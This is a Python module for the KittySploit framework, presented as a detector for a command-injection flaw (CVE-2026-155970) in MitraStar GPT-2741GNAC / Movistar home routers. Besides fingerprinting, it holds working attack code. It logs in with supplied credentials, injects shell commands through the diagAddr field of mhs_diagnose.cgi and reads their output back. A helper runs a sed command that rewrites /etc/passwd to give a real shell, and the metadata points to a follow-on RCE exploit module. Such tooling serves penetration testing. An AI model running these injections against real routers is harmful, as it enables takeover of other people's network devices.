#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""CVE-2026-155970 — MitraStar GPT-2741GNAC mhs_diagnose.cgi injection surface."""

from __future__ import annotations

from kittysploit import *
from lib.protocols.http.http_client import Http_client

import base64
import html
import re
from typing import Optional, Tuple
from urllib.parse import urlencode
class Module(Scanner, Http_client):
    __info__ = {
        "name": "MitraStar GPT-2741GNAC CVE-2026-155970 Detect",
        "description": (
            "Fingerprints MitraStar GPT-2741GNAC / Movistar HGU and checks for "
            "/cgi-bin/mhs_diagnose.cgi. Active confirmation requires "
            "session_key or password (exploit module)."
        ),
        "author": ["KittySploit Team"],
        "severity": "high",
        "cve": ["CVE-2026-155970"],
        "references": [
            "https://gist.github.com/miguelgonpam/fd5be606c1acaf1b1ddf750053d8be4c",
        ],
        "tags": [
            "web",
            "scanner",
            "mitrastar",
            "gpt-2741gnac",
            "router",
            "cve-2026-155970",
        ],
        "agent": {
            "risk": "passive",
            "effects": ["network_probe"],
            "expected_requests": 3,
            "produces": ["tech_hints", "endpoints"],
            "chain": {
                "suggested_followups": [
                    "exploits/linux/router/mitrastar_gpt_2741_cve_2026_155970_rce",
                ],
            },
        },
    }

    LOGIN_PATH = "/login-login.cgi"
    DIAGNOSE_PATH = "/cgi-bin/mhs_diagnose.cgi"
    # cgiFormStringNoNewlines(..., &user_addr, 0x29) on GPT-2741GNAC (CVE-2026-155970).
    DIAG_ADDR_MAXLEN = 0x29
    _CATFILE_PATTERNS = (
        re.compile(r"catFile_0\s*=\s*\"([^\"]*)\"", re.I | re.DOTALL),
        re.compile(r"catFile_0\s*=\s*'([^']*)'", re.I | re.DOTALL),
        re.compile(r"id=[\"']catFile_0[\"'][^>]*>([^<]+)", re.I),
        re.compile(r"catFile_0[^>]*>([^<]{2,})", re.I),
    )
    # snprintf ping buffer is 0x3f bytes â€” keep injections short (use /e*/pa* globs).
    PASSWD_SHELL_FIX_CMD = "sed -i s/cmd// /e*/pa*"

    login_path = OptString(LOGIN_PATH, "Login CGI path", required=False)
    diagnose_path = OptString(DIAGNOSE_PATH, "Diagnostic CGI path", required=False)
    session_key = OptString(
        "",
        "COOKIE_SESSION_KEY value (skip login when set)",
        required=False,
    )
    instalador_key = OptString(
        "",
        "COOKIE_SESSION_INSTALADOR_KEY (usually empty)",
        required=False,
        advanced=True,
    )
    wan_pvc_flag = OptString("0", "wanPVCFlag form field", required=False, advanced=True)

    @staticmethod
    def wrap_diag_command(command: str) -> str:
        cmd = str(command or "").strip()
        if not cmd:
            raise ValueError("command must not be empty")
        if cmd.startswith(";"):
            return cmd
        if cmd.startswith("$("):
            return f";{cmd}"
        return f";{cmd}"

    @staticmethod
    def parse_catfile_output(body: str) -> str:
        text = html.unescape(body or "")
        for pattern in Module._CATFILE_PATTERNS:
            match = pattern.search(text)
            if match:
                chunk = match.group(1)
                chunk = chunk.replace("\\n", "\n").replace("\\r", "\r")
                return chunk.strip()
        return ""

    def _opt_str(self, name: str, default: str = "") -> str:
        opt = getattr(self, name, default)
        if hasattr(opt, "value"):
            return str(opt.value if opt.value is not None else default)
        return str(opt if opt is not None else default)

    def mitrastar_apply_session_cookies(self) -> None:
        if not hasattr(self, "session"):
            raise AttributeError("Mitrastar mixin requires Http_client session")
        key = self._opt_str("session_key").strip()
        if not key:
            return
        inst = self._opt_str("instalador_key").strip()
        self.session.cookies.set("COOKIE_SESSION_KEY", key)
        self.session.cookies.set("COOKIE_SESSION_INSTALADOR_KEY", inst)

    def mitrastar_login(self) -> Tuple[bool, str]:
        if not hasattr(self, "http_request"):
            raise AttributeError("Mitrastar mixin requires Http_client")

        if self._opt_str("session_key").strip():
            self.mitrastar_apply_session_cookies()
            return True, "using configured COOKIE_SESSION_KEY"

        user = self._opt_str("username", "1234") or "1234"
        pwd = self._opt_str("password", "")
        if hasattr(getattr(self, "username", None), "value"):
            user = str(self.username.value or "1234")
        if hasattr(getattr(self, "password", None), "value"):
            pwd = str(self.password.value or "")
        if not pwd:
            return False, "password or session_key required"

        token = base64.b64encode(f"{user}:{pwd}".encode("utf-8")).decode("ascii")
        path = self._opt_str("login_path", Module.LOGIN_PATH)
        resp = self.http_request(
            method="POST",
            path=path,
            data=urlencode({"sessionKey": token, "pass": ""}),
            headers={"Content-Type": "application/x-www-form-urlencoded"},
            session=True,
            allow_redirects=True,
        )
        if not resp:
            return False, "login POST failed"
        cookies = getattr(self.session, "cookies", None)
        if cookies and any(c.name == "COOKIE_SESSION_KEY" for c in cookies):
            return True, "COOKIE_SESSION_KEY set via login-login.cgi"
        set_cookie = resp.headers.get("Set-Cookie", "")
        if "COOKIE_SESSION_KEY" in set_cookie:
            return True, "COOKIE_SESSION_KEY in Set-Cookie"
        if int(resp.status_code or 0) in (200, 302) and "error" not in (resp.text or "").lower():
            return True, "login accepted (verify COOKIE_SESSION_KEY)"
        return False, "MitraStar login failed"

    def _diagnose_headers(self) -> dict:
        return {
            "Content-Type": "application/x-www-form-urlencoded; charset=UTF-8",
            "X-Requested-With": "XMLHttpRequest",
            "Accept": "text/html, */*; q=0.01",
            "Referer": self._opt_str("diagnose_path", Module.DIAGNOSE_PATH),
        }

    def mitrastar_diagnose_inject(self, command: str) -> Tuple[bool, str]:
        """POST diagAddr (tcapi store) then GET to run system(ping â€¦) and read catFile_0."""
        login_ok, login_detail = self.mitrastar_login()
        if not login_ok:
            return False, login_detail

        diag_addr = self.wrap_diag_command(command)
        if len(diag_addr.encode("utf-8", errors="replace")) > Module.DIAG_ADDR_MAXLEN:
            return (
                False,
                f"diagAddr longer than {Module.DIAG_ADDR_MAXLEN} bytes (snprintf/ping buffer is tight)",
            )

        path = self._opt_str("diagnose_path", Module.DIAGNOSE_PATH)
        body = urlencode(
            {
                "wanPVCFlag": self._opt_str("wan_pvc_flag", "0"),
                "diagAddr": diag_addr,
                "diagTestType": "1",
                "PINGFlag": "1",
                "sessionKey": "",
            }
        )
        headers = self._diagnose_headers()
        post = self.http_request(
            method="POST",
            path=path,
            data=body,
            headers=headers,
            session=True,
            timeout=30,
        )
        get = self.http_request(
            method="GET",
            path=path,
            headers=headers,
            session=True,
            timeout=30,
        )

        for label, resp in (("GET", get), ("POST", post)):
            if not resp:
                continue
            out = self.parse_catfile_output(resp.text or "")
            if out:
                return True, out
            if label == "GET" and int(resp.status_code or 0) == 401:
                return False, "diagnostic CGI returned 401 (session invalid)"

        return False, "no catFile_0 output (session or injection failed)"

    def mitrastar_fingerprint(self) -> Tuple[bool, str]:
        for path in (
            self._opt_str("diagnose_path", Module.DIAGNOSE_PATH),
            "/",
            "/login-login.cgi",
        ):
            resp = self.http_request("GET", path, allow_redirects=True, session=False)
            if not resp:
                continue
            body = resp.text or ""
            if "mhs_diagnose.cgi" in body or "MitraStar" in body or "GPT-2741" in body:
                return True, f"fingerprint at {path}"
            if "Movistar" in body and "configurador" in body.lower():
                return True, "Movistar HGU panel"
        return False, "MitraStar/GPT-2741GNAC fingerprints not found"

    def mitrastar_fix_cmdsh_shell(self) -> Tuple[bool, str]:
        """Run sed shortcut to turn /bin/cmdsh into /bin/sh in /etc/passwd (PoC)."""
        return self.mitrastar_diagnose_inject(f"$({Module.PASSWD_SHELL_FIX_CMD})")

    port = OptPort(80, "HTTP port")
    ssl = OptBool(False, "Use HTTPS", required=False)

    def run(self):
        fp_ok, fp_reason = self.mitrastar_fingerprint()
        if not fp_ok:
            return False

        resp = self.http_request("GET", DIAGNOSE_PATH, allow_redirects=False)
        code = int(resp.status_code or 0) if resp else 0
        endpoint_hit = resp is not None and code in (200, 302, 401, 403)

        if not endpoint_hit:
            self.set_info(
                severity="medium",
                cve="CVE-2026-155970",
                reason=f"{fp_reason}; mhs_diagnose.cgi not reachable",
                confidence="low",
            )
            return True

        self.set_info(
            severity="high",
            cve="CVE-2026-155970",
            reason=f"{fp_reason}; {DIAGNOSE_PATH} reachable (HTTP {code})",
            endpoint=DIAGNOSE_PATH,
            confidence="medium",
        )
        return True
